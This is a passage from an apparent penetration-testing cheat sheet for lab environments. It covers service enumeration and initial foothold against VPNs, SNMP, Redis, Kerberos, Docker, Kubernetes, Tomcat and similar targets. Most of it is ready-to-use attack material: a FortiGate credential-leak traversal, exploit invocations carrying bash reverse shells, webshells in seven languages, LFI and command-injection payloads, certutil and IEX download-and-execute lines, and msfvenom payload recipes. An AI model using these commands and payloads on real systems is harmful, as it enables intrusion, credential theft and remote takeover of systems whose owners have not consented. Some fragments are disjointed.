nuclei -u https://$IP -t http/cves/ -tags vpn,fortinet,citrix,pulse,vmware

# Example: FortiGate Credential Leak
curl -sk "https://$IP/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" -o leak.bin
strings leak.bin | grep -iE 'user|pass'

# Example: Citrix Path Traversal
curl -sk "https://$IP/vpn/../vpns/cfg/smb.conf"
```

**Rule:** VPN equipment is usually connected to a domain/AD; Their leaked credential is often the key to enter the internal network. Verify exact version of banner/static files before any Exploit.

## 3.15 SNMP (161/udp)

```bash
# brute community string
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt snmp://TARGET
hydra -P /usr/share/wordlists/SecLists-master/Discovery/SNMP/common-snmp-community-strings.txt snmp://TARGET
onesixtyone -c community.txt TARGET

# Complete walk
snmpwalk -v2c -c public TARGET
snmpwalk -v2c -c public TARGET NET-SNMP-EXTEND-MIB::nsExtendObjects
snmpwalk -v2c -c public TARGET .1.3.6.1.4.1.8072.1.3        # extend
snmpwalk -v2c -c public TARGET 1.3.6.1.2.1.25.4.2.1.2       # processes
snmpwalk -v2c -c public TARGET 1.3.6.1.4.1.77.1.2.25        # users
```

**What to look for:**
- `nsExtendCommand` → script/executable path
- `nsExtendOutputFull` → command output
- `snmp-processes` → running processes
- `snmp-win32-software` → Installed software
- `snmp-win32-users` → Users
- `snmp-netstat` → Open ports

> **IF** `nsExtendCommand` did you see:
> ```
> NET-SNMP-EXTEND-MIB::nsExtendCommand."RESET" = STRING: ./home/john/RESET_PASSWD
> NET-SNMP-EXTEND-MIB::nsExtendOutputFull."RESET" = STRING: Resetting password of kiero to the default value
> ```
> → User password will probably be reset to default → FTP/SSH with `user:user` (eg `kiero:kiero`).

## 3.16 Redis (6379) / Oracle (1521)

```bash
# Redis without auth
redis-cli -h TARGET
# INFO ; CONFIG GET dir
# Write webshell or ssh key:
#   CONFIG SET dir /var/www/html ; CONFIG SET dbfilename shell.php ; SET x "<?php system($_GET[c]);?>" ; SAVE
#   CONFIG SET dir /home/user/.ssh ; CONFIG SET dbfilename authorized_keys ; SET x "ssh-rsa AAAA..." ; SAVE

# Oracle
odat all -s TARGET
odat sidguesser -s TARGET
```

## 3.17 Uncommon services (specific Dante ports/write-ups)

### 3.17.1 FreeSWITCH (8021)

```bash
# nmap: 8021/tcp open ftp-proxy → FreeSWITCH mod_event_socket
searchsploit freeswitch
python3 47799.py TARGET whoami
```

**Chain after getting shell with limited access → Potato:**

```powershell
.\SigmaPotato.exe 'nc64.exe LHOST LPORT -e cmd.exe'
```

### 3.17.2 Aerospike (3003) — CVE-2020-13151

Port `3003/tcp open cgms` → Aerospike.

```bash
searchsploit aerospike
git clone https://github.com/b4ny4n/CVE-2020-13151
python3 cve2020-13151.py --ahost TARGET --cmd "setsid nohup bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1' < /dev/null > /dev/null 2>&1 &"
```

### 3.17.3 Usermin (20000)

Port `20000/tcp open dnp` → Usermin.

```bash
searchsploit Usermin
searchsploit -m 50234
python 50234.py --host TARGET --login cassie --password cassie
```

### 3.17.4 Vesta (8083)

```bash
python3 vesta-rce-exploit.py https://TARGET:8083 jack 3PUKsX98BMupBiCf
```

### 3.17.5 UniSQL / Mouse Server (1978) — Exploit-DB 49601

`1978/tcp open unisql` port.

```bash
python2 49601.py TARGET LHOST shell.bat
# Build shell.bat with PowerShell encoded
echo 'powershell.exe -nop -w hidden -enc <BASE64_PAYLOAD>' > shell.bat
sudo python3 -m http.server 80
```

**Getting the payload on the target (after the initial exploit):**

```cmd
certutil.exe -urlcache -f http://LHOST/payload C:\Windows\Temp\payload
```

### 3.17.6 JDWP (8000) — Java Debug Wire Protocol

```bash
ps aux | grep java
# java -Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y /opt/stats/App.java
searchsploit jdwp
```

**Preparing the SSH key for the target (if initial access is required):**

```bash
ssh-keygen -f ./id_rsa -N ""
cat ./id_rsa.pub
```

On target:

```bash
mkdir -p /home/dev/.ssh
echo "ssh-rsa AAAAB3... kali@kali" > /home/dev/.ssh/authorized_keys
chmod 700 /home/dev/.ssh
chmod 600 /home/dev/.ssh/authorized_keys
```

**Forward port:**

```bash
# Remote forwarding from target to Kali:
ssh -f -N -R 8000:localhost:8000 kali@LHOST

# or Local forwarding from Kali to the target:
chmod 600 id_rsa
ssh -i id_rsa dev@TARGET -L 8000:127.0.0.1:8000
```

**JDWP exploit:**

```bash
python2 46501.py -t 127.0.0.1 -p 8000 --cmd 'busybox nc LHOST 4444 -e sh'
```

To trigger `ServerSocket.accept`, touch another open port such as `5000` or `8080`:

```bash
nc 127.0.0.1 5000
```

Check ports:

```bash
ss -nltp
```

> Note: See Section 6.15 (SSH Key Injection) for more details on SSH key preparation.

### 3.17.7 SQLite DB leaked from the web

## 3.18 LDAP (389 / 636 / 3268 / 3269)

```bash
# 1. Is Anonymous Bind enabled?
ldapsearch -x -H ldap://$IP -s base namingcontexts
ldapsearch -x -H ldap://$IP -b "dc=corp,dc=local" "(objectClass=*)" | head -50

# 2. With Valid Credential — Extract users and groups
ldapsearch -x -H ldap://$IP -D 'corp\user' -w 'Password123' \
  -b 'dc=corp,dc=local' '(objectClass=user)' sAMAccountName description memberOf

# 3. Paging for large domain (otherwise 1000 records will be cut off)
ldapsearch -x -H ldap://$IP -D 'user@corp.local' -w 'pass' \
  -b 'dc=corp,dc=local' -E pr=1000/noprompt '(objectClass=user)' cn

# 4. Search for sensitive fields
ldapsearch -x -H ldap://$IP -D 'user@corp.local' -w 'pass' -b 'dc=corp,dc=local' \
  '(|(userPassword=*)(ms-Mcs-AdmPwd=*)(description=*pass*))' cn userPassword ms-Mcs-AdmPwd

# 5. Quick tools
ldapdomaindump -u 'corp\user' -p 'pass' $IP -o ldap_dump/
windapsearch -d corp.local -u user -p pass --daemon --priv   # daemon→Domain Admins
ldeep ldap -u user -p pass -d corp.local -s ldap://$IP all
nxc ldap $IP -u user -p pass --users --groups --pass-pol
```

**Notes:** 3268 is the LDAP on Global Catalog (more suitable for forest). 636 TLS only. If Anonymous Bind was closed, `ldapsearch` would give a `operationsError` or `strong(er) authentication required` error — this means the service is healthy, not that the Enum is not possible. `adidnsdump -u 'corp\user' -p pass $IP` reads internal DNS records (hunting hidden hosts).

## 3.19 Kerberos (88)

```bash
# 1. Counting users (no login, no account lock)
kerbrute userenum -d corp.local --dc $DC /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# 2. Password Spraying (Beware of Lockout: 1 password for all, with spaces)
kerbrute passwordspray -d corp.local --dc $DC users.txt 'Summer2025!' --delay 500ms

# 3. AS-REP Roasting (user without Preauth)
impacket-GetNPUsers corp.local/ -dc-ip $DC -usersfile users.txt -no-pass -format hashcat -outputfile asrep.hash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt

# 4. Kerberoasting (with SPN)
impacket-GetUserSPNs corp.local/user:pass -dc-ip $DC -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash rockyou.txt

# 5. Work with tickets
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=$PWD/ticket.ccache
impacket-psexec corp.local/user@host.corp.local -k -no-pass
```

**Common errors:** `KRB_AP_ERR_SKEW` → time difference (more than 5 minutes); `KDC_ERR_C_PRINCIPAL_UNKNOWN` → There is no user; `STATUS_MORE_PROCESSING_REQUIRED` is normal. Before any Kerberos attack, synchronize the clock with `sudo ntpdate $DC` or `rdate`.

## 3.20 VNC (5900 / 5800)

```bash
nmap -p5900 -sV --script vnc-info,realvnc-auth-bypass $IP
vncviewer $IP::5900
nxc vnc $IP -u '' -p ''            # Test without authentication
hydra -P rockyou.txt -t 4 vnc://$IP
# Password stored in ~/.vnc/passwd on victim host
vncpasswd -f < ~/.vnc/passwd       # If not, with the vncdecrypt tool
```

## 3.21 IPMI (623/UDP)

```bash
nmap -sU -p623 --script ipmi-version $IP
ipmitool -I lanplus -H $IP -U ADMIN -P '' chassis status
ipmitool -I lanplus -H $IP -U ADMIN -P '' user list
# RAKP hash extraction (crackable password)
msfconsole -q -x 'use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS '$IP'; run'
hashcat -m 7300 ipmi.hash rockyou.txt
```

## 3.22 Docker API (2375 / 2376) and containerd

```bash
curl -s http://$IP:2375/version
curl -s http://$IP:2375/containers/json
docker -H tcp://$IP:2375 ps
docker -H tcp://$IP:2375 images

# Escape to the host: mount the root of the host inside the container
docker -H tcp://$IP:2375 run -v /:/mnt --rm -it alpine chroot /mnt sh
# Or simpler: running the privileged container and mount
docker -H tcp://$IP:2375 run --privileged -v /:/host --rm -it alpine sh
```

**Note:** 2376 is TLS version; If the certificate is not valid, use `--tlsverify=false` or `curl -k`. 2375 service without TLS usually means root access to the host.

## 3.23 Kubernetes (6443 / 10250 / 10255 / 2379 / 30000-32767)

```bash
# Anonymous API
curl -k https://$IP:6443/version
curl -k https://$IP:6443/api/v1/namespaces/default/pods
kubectl --server=https://$IP:6443 --token=$TOKEN --insecure-skip-tls-verify get pods -A

# Kubelet — command execution in Pod (if anonymous auth is enabled)
curl -k https://$IP:10250/pods
curl -k -XPOST "https://$IP:10250/run/default/mypod/mypod?cmd=id"
curl -k "https://$IP:10250/exec/default/mypod/mypod?command=id&output=1"

# Kubelet read-only (10255)
curl -s http://$IP:10255/pods | jq -r '.items[].metadata.name'

# etcd without authentication — Secrets keys
etcdctl --endpoints=https://$IP:2379 --insecure-skip-tls-verify get / --prefix --keys-only
etcdctl --endpoints=http://$IP:2379 get /registry/secrets/default/flag --print-value-only
```

**Common escape path in K8s:** ServiceAccount token in `/var/run/secrets/kubernetes.io/serviceaccount/token` → `kubectl auth can-i --list` → If you have `create pods` or `get secrets`, read database/registry secrets or create Pod with `hostPath: /`.

## 3.24 Elasticsearch (9200 / 9300)

```bash
curl -s http://$IP:9200/
curl -s http://$IP:9200/_cat/indices?v
curl -s "http://$IP:9200/_search?pretty&size=50"
curl -s "http://$IP:9200/users/_search?pretty"      # Possible indexes: users, credentials, logs
curl -s http://$IP:9200/_nodes/settings?pretty | grep -i path
```

## 3.25 Memcached (11211)

```bash
nc -nv $IP 11211
stats
stats items
stats cachedump 1 100
get <key>
# or one-line
echo -e 'stats items\nstats cachedump 1 100\nquit' | nc -w2 $IP 11211
```

## 3.26 rsync (873)

```bash
rsync -av --list-only rsync://$IP/
rsync -av rsync://$IP/module/ ./loot/
rsync -av rsync://$IP/module/ ./loot/ --exclude 'proc' --exclude 'sys'
```

## 3.27 TFTP (69/UDP)

```bash
tftp $IP
tftp> get /etc/passwd
# or
atftp --get -r /etc/passwd -p $IP
```

## 3.28 NTP (123/UDP)

```bash
ntpq -c rv $IP
ntpq -c peers $IP
nmap -sU -p123 --script ntp-monlist $IP
# Amplify/time spoofing attacks → check version and monlist
```

## 3.29 WebDAV (80/443/8080)

```bash
nmap -p80 --script http-webdav-scan $IP
davtest -url http://$IP
cadaver http://$IP
curl -X OPTIONS -i http://$IP/            # Allow: PUT, MOVE, COPY?
curl -X PUT -d 'test' http://$IP/test.txt
# Webshell upload
curl -X PUT --data-binary @shell.aspx http://$IP/shell.aspx
curl -X MOVE -H 'Destination: http://$IP/shell.aspx' http://$IP/shell.txt
```

## 3.30 Apache Tomcat (8080 / 8009)

```bash
# Manager page
curl -s http://$IP:8080/manager/html -o /dev/null -w '%{http_code}\n'
msfconsole -q -x 'use auxiliary/scanner/http/tomcat_mgr_login; set RHOSTS '$IP'; run'

# Building and deploying WAR (after finding administrator creds)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o shell.war
curl -u 'tomcat:s3cret' -T shell.war "http://$IP:8080/manager/text/deploy?path=/shell&update=true"
curl "http://$IP:8080/shell/"

# AJP (8009) — Ghostcat
nmap -p8009 --script ajp-* $IP
```

## 3.31 Jenkins (8080 / 50000)

```bash
curl -s http://$IP:8080/ | grep -i jenkins
# Script Console (requires admin)
curl -s -X POST http://$IP:8080/script -d 'script=println("id".execute().text)'
# CLI
java -jar jenkins-cli.jar -s http://$IP:8080/ -auth user:pass who-am-i
# Vulnerable versions
nuclei -u http://$IP:8080 -t http/cves/2018/CVE-2018-1000861.yaml
```

## 3.32 GitLab / Jira / Confluence / Harbor

```bash
# Public version and paths
curl -s http://$IP/help | grep -i version
curl -s http://$IP/-/metrics | head
# GitLab: Open Registration → Public Projects → CI Secrets
# Jira/Confluence: CVE-2023-22515 / CVE-2022-26134 / CVE-2019-3396
# Harbor: public projects, upload infected image
```

## 3.33 SMTP Deep (25 / 465 / 587)

```bash
# Counting users
smtp-user-enum -M VRFY -U users.txt -t $IP
smtp-user-enum -M RCPT -U users.txt -t $IP -D corp.local
# Open Relay test
swaks --to victim@corp.local --from ceo@corp.local --server $IP --body 'test'
# Send with authentication
swaks --to user@corp.local --server $IP:587 -tls --auth LOGIN --auth-user u --auth-password p
```

## 3.34 DNS Deep (53)

```bash
# Zone Transfer
dig axfr @$NS corp.local
dnsrecon -d corp.local -t axfr
# Brute Subdomain
puredns bruteforce subdomains.txt corp.local -r resolvers.txt
dnsx -d corp.local -w subdomains.txt -a -resp
# Wildcard & DNSSEC
dig +short anything.corp.local
dig DNSKEY corp.local @$NS
# Reverse
dnsrecon -r 10.10.10.0/24 -n $NS
```

## 3.35 SNMP Deep (161/UDP)

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP
snmpwalk -v2c -c public $IP
snmpbulkwalk -v2c -c public -Cn0 -Cr50 $IP 1.3.6.1.2.1.25.4.2.1.2   # processes
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25                   # Windows users
snmp-check $IP -c public
```

## 3.36 Less common services — quick check

| Service | Port | Command/vector |
|---|---|---|
| Zabbix | 10051 | `zabbix_agent` API, `nuclei -tags zabbix`, version → CVE |
| Grafana | 3000 | `admin:admin`, CVE-2021-43798 (Path Traversal) |
| RabbitMQ | 15672 | `guest:guest`, queues and credentials inside messages |
| ActiveMQ | 61616 | CVE-2023-46604 (OpenWire RCE) |
| Solr | 8983 | `/solr/admin/cores?action=STATUS`, Velocity RCE |
| CouchDB | 5984 | `/_all_dbs`, `_users`, CVE-2017-12635 (Admin Bypass) |
| InfluxDB | 8086 | `/query?q=SHOW DATABASES`, no Auth |
| Consul | 8500 | `/v1/agent/self`, `/v1/kv/?recurse` |
| etcd | 2379 | `etcdctl get / --prefix` |
| Graylog | 9000 | API Token/Version → CVE |
| Harbor | 443 | Public Project → Image → Secret |
| Portainer | 9000/9443 | Version < 2.16 → Create Admin |
| Jupyter | 8888 | `/api/kernels` without token → RCE |
| Selenium Grid | 4444 | `/wd/hub/session` → Running the browser on the host |
| Supervisord | 9001 | XML-RPC `supervisor.getAllProcessInfo` |
| NFS | 2049 | `showmount -e`, `no_root_squash` |
| R-services | 512-514 | `rlogin`/`rsh`/`rexec` without password |
| X11 | 6000 | `xdpyinfo -display $IP:0` → Keylog/Screenshot |
| LDAP Admin | 389 | `ldapdomaindump` |
| WinRM | 5985/5986 | `evil-winrm`, `nxc winrm` |
| VNC | 5900 | No Auth / weak password |
| IPMI | 623/UDP | Hash RAKP |
| Printer | 9100/631 | PJL/PostScript → File Read |


# 4. Foothold, Shell and file transfer

## 4.1 Reverse shell selection tree

```
Do you have RCE (from web/service)
 ├── Linux? → bash/nc/python reverse shell (4.2)
 ├── Windows? → nc.exe / powershell reverse / ConPtyShell (4.3)
 └── filtered? → Base64 encode, or get help from revshells.com
Always hit the listener first: nc -lvnp LPORT (or rlwrap for Linux)
```

## 4.2 Reverse Linux shells

```bash
# listener
rlwrap -cAr nc -lvnp 443

# payloads (run one)
bash -i >& /dev/tcp/LHOST/443 0>&1
bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1'
nc -e /bin/bash LHOST 443
busybox nc LHOST 443 -e sh
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("LHOST",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
# Stable in the background:
setsid nohup bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1' < /dev/null > /dev/null 2>&1 &
```

## 4.3 Reverse Windows shells

```powershell
# nc
nc64.exe LHOST 4444 -e cmd.exe
nc64.exe LHOST 4444 -e powershell

# PowerShell one-liner
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('LHOST',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()};$c.Close()"
```

## 4.4 TTY Upgrade (Required on Linux)

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# or
script /dev/null -c bash
export TERM=xterm
# Ctrl+Z
stty raw -echo; fg
# Enter twice
stty size            # To set the size: stty rows 50 cols 200
```

## 4.5 File transfer (all modes)

```bash
# Server on Kali
sudo python3 -m http.server 80
# or impacket-smbserver for Windows:
impacket-smbserver share $(pwd) -smb2support

# Download on target Linux
wget http://LHOST/linpeas.sh -O /tmp/linpeas.sh
curl http://LHOST/linpeas.sh -o /tmp/linpeas.sh
# Without wget/curl:
exec 3<>/dev/tcp/LHOST/80; echo -e "GET /file HTTP/1.0\n\n">&3; cat <&3

# Download on the target Windows
certutil -urlcache -f http://LHOST/nc.exe nc.exe
powershell iwr -uri http://LHOST/nc.exe -OutFile nc.exe
powershell "(New-Object Net.WebClient).DownloadFile('http://LHOST/nc.exe','C:\Windows\Tasks\nc.exe')"
# From SMB:
copy \\LHOST\share\nc.exe .
```

---


## 4.6 PHP Wrapper
### 4.6.1 php://filter
```php
index.php?xxx=php://filter/convert.base64-encode/resource=admin.php
```

#### 4.6.1.1 data:// text/plain
```php
index.php?xxx=data://text/plain,<?php%20echo%20system('ls');?>
```
```php
echo -n '<?php echo system($_GET["cmd"]);?>' | base64
```
```php
index.php?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls
```

##### 4.6.1.1.1 ?page=php://input
body (POST request)
```php
<?php system($_GET['cmd']); ?>
```
```php
?page=php://input&cmd=whoami
```
=>
```bash
curl -X POST "http://target.com/index.php?page=php://input&cmd=id" -d '<?php system($_GET["cmd"]); ?>'
```
	cmd=bash -i >& /dev/tcp/YOUR_IP/4444 0>&1
## 4.7 Test
1- Creating a test file
2-?page=http://example.com
	include(): http:// wrapper is disabled
	allow_url_include = Off
3-/info.php OR /phpinfo.php
## 4.8 Usage
```http
```

```http
index.php?page=http://YOUR_IP/php_backdoor.php&cmd=ls
```



### 4.8.1 PHP Webshell

```php
<?php
if (isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>
```

#### 4.8.1.1 Java Webshell (JSP)

```java
<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        out.println("<pre>");
        while ((line = reader.readLine()) != null) {
            out.println(line);
        }
        out.println("</pre>");
    }
%>
```
#### 4.8.1.2 ASP Classic Webshell

```c#
<%
Set shell = CreateObject("WScript.Shell")
Set exec = shell.Exec(Request("cmd"))
Set output = exec.StdOut
Response.Write "<pre>" & output.ReadAll() & "</pre>"
%>
```

#### 4.8.1.3 ASP.NET (C#) Webshell

```c#
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
    protected void Page_Load(object sender, EventArgs e)
    {
        string cmd = Request.QueryString["cmd"];
        if (!string.IsNullOrEmpty(cmd))
        {
            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd);
            psi.RedirectStandardOutput = true;
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            Process proc = Process.Start(psi);
            StreamReader sr = proc.StandardOutput;
            string output = sr.ReadToEnd();
            Response.Write("<pre>" + output + "</pre>");
        }
    }
</script>
```

#### 4.8.1.4 Node.js Webshell (Express.js)

```js
const express = require('express');
const { exec } = require('child_process');
const app = express();

app.get('/shell', (req, res) => {
    const cmd = req.query.cmd;
    if (cmd) {
        exec(cmd, (error, stdout, stderr) => {
            if (error) return res.send(`Error: ${error.message}`);
            if (stderr) return res.send(`Stderr: ${stderr}`);
            res.send(`<pre>${stdout}</pre>`);
        });
    } else {
        res.send('No cmd parameter provided.');
    }
});

app.listen(3000, () => console.log('Server running on port 3000'));
```

#### 4.8.1.5 Python Webshell (Flask)

```python
from flask import Flask, request
import subprocess

app = Flask(__name__)

@app.route('/shell')
def shell():
    cmd = request.args.get('cmd')
    if cmd:
        output = subprocess.getoutput(cmd)
        return f"<pre>{output}</pre>"
    return "No cmd parameter provided."

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
```

#### 4.8.1.6 Perl Webshell

```perl
#!/usr/bin/perl
use CGI qw(:standard);
print header;
print start_html('Perl Shell');

my $cmd = param('cmd');
if ($cmd) {
    my $output = `$cmd 2>&1`;
    print "<pre>$output</pre>";
} else {
    print "No cmd parameter provided.";
}

print end_html;
```



#### 4.8.1.7 PHP Webshell
	http://<target-ip>/shell.php?cmd=whoami

#### 4.8.1.8 Java Webshell (JSP) (continued)
	http://<target-ip>/shell.jsp?cmd=whoami

#### 4.8.1.9 ASP Classic Webshell (continued)
	http://<target-ip>/shell.asp?cmd=whoami

#### 4.8.1.10 ASP.NET (C#) Webshell (continued)
	http://<target-ip>/shell.aspx?cmd=whoami

#### 4.8.1.11 Node.js Webshell
	http://<target-ip>:3000/shell?cmd=whoami

#### 4.8.1.12 Python Webshell (Flask) (continued)
	http://<target-ip>:5000/shell?cmd=whoami

#### 4.8.1.13 Perl Webshell (continued)
	http://<target-ip>/cgi-bin/shell.pl?cmd=whoami




## 4.9 "CMD" or "PowerShell"

```
(dir 2>&1 *`|echo CMD);&<# rem #>echo PowerShell
```
=>
```
(dir%202%3E%261%20*%60%7Cecho%20CMD)%3B%26%3C%23%20rem%20%23%3Eecho%20PowerShell
```

--------

nc -lnvp 4444 =>
pwsh  =>
```
$Text = '$client = New-Object System.Net.Sockets.TCPClient("X.X.X.X",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
```
=>

```
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
```
=>

```
$EncodedText =[Convert]::ToBase64String($Bytes)
```
=>

$EncodedText   =>   JABjAGwAaQBlAG4Ad....
exit     =>

```
curl http://X.X.X.X/uploads/simple-backdoor.pHP?cmd=powershell%20-enc%20      JABjAGwAaQBlAG4Ad.....
```
=>
(nc -lnvp 4444)  ->  ipconfig

ls -la /usr/share/webshells

---------

## 4.10 Powercat
```
python3 -m http.server 80
```
=>
nc -nvlp 4444

```
IEX (New-Object System.Net.Webclient).DownloadString("http://10.10.10.10/powercat.ps1");powercat -c 10.10.10.10 -p 4444 -e powershell
```
=>

```
IEX%20(New-Object%20System.Net.Webclient).DownloadString(%22http%3A%2F%2F10.10.10.10%2Fpowercat.ps1%22)%3Bpowercat%20-c%2010.10.10.10%20-p%204444%20-e%20powershell
```



```
popen(f'echo "{user_input}"')
```
=====>
```
echo " input "
```
=====>
```
data=$(cat /etc/passwd); echo "$data"
```

" && id && "

"; id; #"

=====>   LFI

### 4.10.1 eval()
"Run this text string like real code"
user_input = "1 + 2"
eval(user_input)

#### 4.10.1.1 popen()
"Execute a shell command and get its output"
popen("echo test")
popen("echo " + user_input)
popen(f'echo "test"')




## 4.11 Shell stabilization (full TTY)

```bash
# 1. Python PTY (most common)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then: Ctrl+Z
stty raw -echo; fg
reset
export TERM=xterm-256color SHELL=/bin/bash
stty rows 40 cols 160

# 2. script (if not python)
script -qc /bin/bash /dev/null

# 3. socat (full duplex)
# On Kali:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# On target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:$LHOST:4444

# 4. rlwrap for simple shells
rlwrap -cAraiZe nc -lvnp 4444

# 5. Managing multiple shells with pwncat-cs
pwncat-cs -lp 4444
# Then: Ctrl+D → persist, upload/download, privesc enumeration
```

## 4.12 Payload matrix with msfvenom

```bash
# Linux
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o sh.elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o m.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o sh.bin

# Windows — Staged
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o m.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=$LHOST LPORT=443 -f exe -o mhttps.exe
# Windows — Stageless
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o sh.exe
# DLL / Service / MSI / HTA / LNK / ISO
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f dll -o evil.dll
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f msi -o evil.msi
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f hta-psh -o evil.hta
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f psh -o evil.ps1

# Web
msfvenom -p php/reverse_php LHOST=$LHOST LPORT=$LPORT -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o shell.war
msfvenom -p python/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o shell.py

# Mac / Android (in case of scope)
msfvenom -p osx/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f macho -o sh.macho
msfvenom -p android/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -o evil.apk
```

| The need | Format | Tip |
|---|---|---|
| Direct execution of Windows | `exe`, `exe-service` | `exe-service` for service |
| DLL Hijacking | `dll` | Name the DLL exactly as intended |
| Office macro | `vba` | `-f vba` then paste in the macro |
| HTA | `hta-psh` | `mshta http://...` |
| LNK | `-f psh` + build LNK | Purpose: `powershell -w hidden -enc ...` |
| MSI | `msi` | `msiexec /i evil.msi /qn` |
| War | `war` | Tomcat Manager |
| ASPX | `aspx` | `-p windows/x64/shell_reverse_tcp -f aspx` |
| Python | `raw` | To run directly with python3 |
| Staged | `meterpreter/reverse_*` | Need a handler with the same payload |
| Stageless | `shell_reverse_*` | Larger file, no need for second step |

```bash
# Standard listeners
nc -lvnp $LPORT
rlwrap -cAraiZe nc -lvnp $LPORT
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_https; set LHOST $LHOST; set LPORT 443; set ExitOnSession false; run -j"
```

## 4.13 Exit from the network (Egress) and select the port

| Limitation | Suggested method |
|---|---|
| Only 80/443 open | Reverse HTTPS, Chisel with `--tls`, payload on 443 |
| DNS only | DNS Tunneling (dnscat2, iodine), C2 with DNS Beacon |
| ICMP only | icmpsh, ptunnel-ng (in test environment) |
| Corporate proxy | `proxychains4`, `--proxy` in tools, SOCKS5 |
| No tool download | Living off the Land (LOLBins), PowerShell/Certutil |

```bash
# check out
curl -s -o /dev/null -w '%{http_code}' http://$LHOST:8000/
nc -zv $LHOST 443
nslookup test.$LHOST
```

**Rule:** Before selecting Payload, test network exit; Payload on a closed port just wastes time.


# 5. Local Enumeration after Shell

## 5.1 Chapter 5 decision tree

```
Shell obtained
 ├── Linux?
 │ ├── Basic information: id; whoami hostname; uname -a; cat /etc/os-release
 │ ├── Automatic scan: linpeas.sh + lse.sh (both)
 │ ├── Timer monitor: pspy64 (for cron/root processes)
 │ └── Manual: sudo -l; SUID; capabilities; cron; writable credits
 └── Windows?
       ├── Basic information: whoami /all; systeminfo; net user
       ├── Automatic scan: winPEAS + PowerUp (Invoke-AllChecks)
       └── manual: whoami /priv; services; schtasks; registry; credits
```

## 5.2 Run linPEAS / winPEAS

```bash
# Linux — run without writing to disk (stream to Kali)
wget -q -O- LHOST:9999/linpeas.sh | sh | nc LHOST 9002
wget -q -O- 10.10.14.5:9999/linpeas.sh | sh | nc 10.10.14.5 9002
# or ordinary
curl http://LHOST/linpeas.sh | sh
./linpeas.sh -a                     # complete

# Linux Smart Enumeration (Supplement)
wget http://LHOST/lse.sh; chmod +x lse.sh; ./lse.sh -l 2
# Method 1
wget https://lse.sh/... -O lse.sh
chmod +x lse.sh
./lse.sh
```

```powershell
# Windows winPEAS
iex(new-object net.webclient).downloadstring('http://LHOST:9999/winPEASany.ps1')
iex(new-object net.webclient).downloadstring('http://10.10.14.5:9999/Invoke-winPEAS.ps1')
Invoke-winPEAS >> .out
.\winPEASx64.exe
# PowerUp
powershell -ep bypass -command "& { . .\PowerUp.ps1; Invoke-AllChecks }"
```

**Look for the following in the linPEAS output (in order of priority):**

| Color | Meaning |
|-----|------|
